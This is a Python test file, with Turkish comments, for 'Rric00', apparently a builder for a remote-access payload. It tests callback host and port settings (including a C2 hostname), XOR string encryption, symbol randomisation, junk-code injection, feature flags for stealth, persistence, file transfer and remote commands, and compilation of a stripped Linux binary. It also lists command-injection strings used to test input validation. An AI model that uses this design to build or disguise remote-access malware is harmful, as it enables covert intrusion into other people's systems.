"""
Rric00 Generator Test Süiti (Unit & Integration Tests)
tests/test_generator.py
"""

import os
import stat
import subprocess
import sys
import unittest
from pathlib import Path

# Proje kök dizinini Python yoluna ekle
PROJECT_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(PROJECT_ROOT))
sys.path.insert(0, str(PROJECT_ROOT / "generator"))

from generator.core.config_patcher import ConfigPatcher
from generator.core.compiler import PayloadCompiler
from generator.core.obfuscator import PayloadObfuscator, VariableRandomizer, JunkCodeInjector
from generator.builder import parse_arguments, show_current_settings, show_build_summary, print_rich_banner
from rich.console import Console
import io


class TestConfigPatcher(unittest.TestCase):
    def setUp(self):
        self.patcher = ConfigPatcher()

    def test_valid_ipv4_and_port(self):
        valid, msg = self.patcher.validate_config("192.168.1.100", 4444)
        self.assertTrue(valid)
        self.assertIn("geçerli", msg.lower())

    def test_valid_domain_and_port(self):
        valid, msg = self.patcher.validate_config("c2.example.com", 8080)
        self.assertTrue(valid)

    def test_valid_ipv6(self):
        valid, msg = self.patcher.validate_config("::1", 5099)
        self.assertTrue(valid)

    def test_invalid_ports(self):
        invalid_ports = [0, -1, 65536, 100000, "abc", None]
        for port in invalid_ports:
            valid, msg = self.patcher.validate_config("127.0.0.1", port)
            self.assertFalse(valid, f"Port {port} geçersiz olmalıydı ama kabul edildi")

    def test_empty_host(self):
        valid, _ = self.patcher.validate_config("", 4444)
        self.assertFalse(valid)
        valid, _ = self.patcher.validate_config("   ", 4444)
        self.assertFalse(valid)

    def test_invalid_ip_formats(self):
        invalid_ips = ["999.999.999.999", "256.0.0.1", "1.2.3.256", "1.1.1.1.1"]
        for ip in invalid_ips:
            valid, msg = self.patcher.validate_config(ip, 4444)
            self.assertFalse(valid, f"Geçersiz IP {ip} reddedilmeliydi")
            self.assertIn("geçersiz", msg.lower())

    def test_injection_rejection(self):
        malicious_hosts = [
            '127.0.0.1"; system("calc");',
            '127.0.0.1\n-DFOO=1',
            '127.0.0.1`whoami`',
            '127.0.0.1$USER',
            '127.0.0.1 -DEXTRA',
            '127.0.0.1\\0',
        ]
        for host in malicious_hosts:
            valid, msg = self.patcher.validate_config(host, 4444)
            self.assertFalse(valid, f"Zararlı host kabul edilmemeliydi: {host}")

    def test_build_compiler_defines_default(self):
        defines = self.patcher.build_compiler_defines(
            lhost="127.0.0.1",
            lport=4444,
            silent=True
        )
        self.assertIn('-DDEFAULT_HOST="127.0.0.1"', defines)
        self.assertIn("-DDEFAULT_PORT=4444", defines)
        self.assertIn("-DSILENT_MODE", defines)
        self.assertIn("-DENABLE_CRYPTO=0", defines)
        self.assertIn("-DENABLE_STEALTH=0", defines)
        self.assertIn("-DENABLE_FILETRANSFER=0", defines)
        self.assertIn("-DENABLE_PERSISTENCE=0", defines)
        self.assertIn("-DENABLE_COMMANDS=0", defines)

    def test_build_compiler_defines_no_silent_and_features(self):
        defines = self.patcher.build_compiler_defines(
            lhost="10.0.0.1",
            lport=5099,
            silent=False,
            enable_crypto=True,
            enable_stealth=True,
            enable_filetransfer=True,
            enable_persistence=True,
            enable_commands=True,
            heartbeat_interval=15,
            max_reconnect=5
        )
        self.assertNotIn("-DSILENT_MODE", defines)
        self.assertIn("-DENABLE_CRYPTO=1", defines)
        self.assertIn("-DENABLE_STEALTH=1", defines)
        self.assertIn("-DENABLE_FILETRANSFER=1", defines)
        self.assertIn("-DENABLE_PERSISTENCE=1", defines)
        self.assertIn("-DENABLE_COMMANDS=1", defines)
        self.assertIn("-DHEARTBEAT_INTERVAL=15", defines)
        self.assertIn("-DMAX_RECONNECT_ATTEMPTS=5", defines)


class TestPayloadObfuscator(unittest.TestCase):
    def setUp(self):
        self.obfuscator = PayloadObfuscator()

    def test_random_key_bounds(self):
        for _ in range(50):
            key = self.obfuscator.generate_random_key()
            self.assertTrue(1 <= key <= 254)
            self.assertNotEqual(key, 0)
            self.assertNotEqual(key, 255)

    def test_xor_encryption_decryption(self):
        plaintext = "Rric00_SUPER_SECRET_PAYLOAD"
        key = 0x5C
        encrypted = self.obfuscator.xor_encrypt_string(plaintext, key)
        decrypted = bytes([b ^ key for b in encrypted]).decode("utf-8")
        self.assertEqual(plaintext, decrypted)

    def test_c_xor_array_null_terminator_safety(self):
        plaintext = "HEARTBEAT"
        key = 0xAA
        c_code = self.obfuscator.generate_c_xor_array("hb_msg", plaintext, key)

        # C kodunda sizeof(hb_msg) kullanılmalı (sizeof - 1 DEĞİL)
        self.assertIn("crypto_xor_string(hb_msg, sizeof(hb_msg), 0xAA);", c_code)
        self.assertNotIn("sizeof(hb_msg) - 1", c_code)

        # Son bayt 0x00 ^ key olmalı, böylece XOR edilince 0x00 (null-terminator) olur
        expected_last_byte = f"0x{0x00 ^ key:02x}"
        self.assertIn(expected_last_byte, c_code)


class TestPayloadCompiler(unittest.TestCase):
    def setUp(self):
        self.compiler = PayloadCompiler()
        self.test_output = PROJECT_ROOT / "generator" / "output" / "test_unit_payload"

    def tearDown(self):
        if self.test_output.exists():
            self.test_output.unlink()

    def test_check_dependencies(self):
        deps = self.compiler.check_dependencies()
        self.assertIn("gcc", deps)
        self.assertIn("mingw", deps)
        self.assertIn("strip", deps)
        self.assertTrue(deps["gcc"], "Sistemde gcc kurulu olmalıdır")

    def test_get_client_sources(self):
        sources = self.compiler.get_client_sources()
        self.assertGreater(len(sources), 0)
        for s in sources:
            self.assertTrue(s.exists(), f"Kaynak dosya mevcut değil: {s}")

    def test_compile_invalid_os(self):
        success, msg = self.compiler.compile("freebsd", str(self.test_output))
        self.assertFalse(success)
        self.assertIn("Desteklenmeyen", msg)

    def test_missing_source_files_error(self):
        fake_compiler = PayloadCompiler(root_dir="/tmp/non_existent_rric00_dir_12345")
        success, msg = fake_compiler.compile("linux", str(self.test_output))
        self.assertFalse(success)
        self.assertIn("eksik", msg.lower())

    def test_compile_linux_e2e(self):
        patcher = ConfigPatcher()
        defines = patcher.build_compiler_defines(
            lhost="127.0.0.1",
            lport=5099,
            silent=True
        )
        success, msg = self.compiler.compile(
            target_os="linux",
            output_binary=str(self.test_output),
            defines=defines,
            strip=True
        )
        self.assertTrue(success, f"Linux derlemesi başarısız: {msg}")
        self.assertTrue(self.test_output.exists())
        self.assertGreater(self.test_output.stat().st_size, 0)
        # Çalıştırılabilir izin kontrolü
        file_mode = self.test_output.stat().st_mode
        self.assertTrue(bool(file_mode & stat.S_IXUSR))


class TestBuilderCLI(unittest.TestCase):
    def test_cli_silent_toggle(self):
        # Varsayılan: silent=True
        orig_argv = sys.argv
        try:
            sys.argv = ["builder.py", "--lhost", "127.0.0.1", "--lport", "4444"]
            args = parse_arguments()
            self.assertTrue(args.silent)

            # --no-silent verildiğinde: silent=False
            sys.argv = ["builder.py", "--no-silent"]
            args = parse_arguments()
            self.assertFalse(args.silent)

            # --silent verildiğinde: silent=True
            sys.argv = ["builder.py", "--silent"]
            args = parse_arguments()
            self.assertTrue(args.silent)

            # Obfuscation bayrakları testi
            sys.argv = [
                "builder.py",
                "--lhost", "10.0.0.1",
                "--lport", "9000",
                "--randomize-vars",
                "--junk-code",
                "--junk-count", "25",
            ]
            args = parse_arguments()
            self.assertTrue(args.randomize_vars)
            self.assertTrue(args.junk_code)
            self.assertEqual(args.junk_count, 25)
        finally:
            sys.argv = orig_argv

    def test_interactive_helpers_output(self):
        """show_current_settings ve show_build_summary fonksiyonlarının hatasız çalıştığını doğrular."""
        buf = io.StringIO()
        test_console = Console(file=buf, force_terminal=False)

        # Tablo basım testleri
        show_current_settings(console=test_console)
        out = buf.getvalue()
        self.assertIn("Rric00 Payload Yapılandırması", out)
        self.assertIn("127.0.0.1", out)
        self.assertIn("4444", out)

        buf = io.StringIO()
        test_console = Console(file=buf, force_terminal=False)
        show_build_summary(
            console=test_console,
            lhost="192.168.1.50",
            lport=8080,
            target_os="linux",
            silent=True,
            crypto=True,
            stealth=False,
            filetransfer=False,
            persistence=False,
            commands=False,
            strip=True,
            output="output/test_bin",
            randomize_vars=True,
            junk_code=True,
        )
        out = buf.getvalue()
        self.assertIn("192.168.1.50", out)
        self.assertIn("8080", out)
        self.assertIn("output/test_bin", out)


class TestVariableRandomizer(unittest.TestCase):
    def setUp(self):
        self.randomizer = VariableRandomizer(prefix="_tst")

    def test_random_name_generation(self):
        name = self.randomizer._generate_random_name(length=10)
        self.assertTrue(name.startswith("_tst"))
        self.assertEqual(len(name), 14)  # 4 prefix + 10 chars
        self.assertTrue(name.replace("_", "").isalnum())

    def test_header_generation_and_mapping(self):
        symbols = ["func_alpha", "var_beta"]
        header = self.randomizer.build_rename_header(symbols)
        self.assertIn("#ifndef _RRIC00_RENAMES_H", header)
        self.assertIn("#define func_alpha", header)
        self.assertIn("#define var_beta", header)
        self.assertEqual(len(self.randomizer.mapping), 2)
        self.assertIn("func_alpha", self.randomizer.mapping)
        self.assertIn("var_beta", self.randomizer.mapping)

    def test_compiler_flag(self):
        flag = self.randomizer.get_compiler_flag("/tmp/renames.h")
        self.assertEqual(flag, "-include /tmp/renames.h")


class TestJunkCodeInjector(unittest.TestCase):
    def setUp(self):
        self.injector = JunkCodeInjector(count=5)

    def test_junk_header_generation(self):
        header = self.injector.generate_junk_header()
        self.assertIn("#ifndef _RRIC00_JUNK_H", header)
        self.assertIn("#define _RRIC00_JUNK_H", header)
        self.assertIn("__attribute__((used))", header)
        self.assertIn("#include <stdlib.h>", header)

    def test_custom_count(self):
        inj = JunkCodeInjector(count=12)
        header = inj.generate_junk_header()
        # Her fonksiyon _j ile başlar
        count = header.count("__attribute__((used))")
        self.assertEqual(count, 12)

    def test_compiler_flag(self):
        flag = self.injector.get_compiler_flag("/tmp/junk.h")
        self.assertEqual(flag, "-include /tmp/junk.h")


if __name__ == "__main__":
    unittest.main()
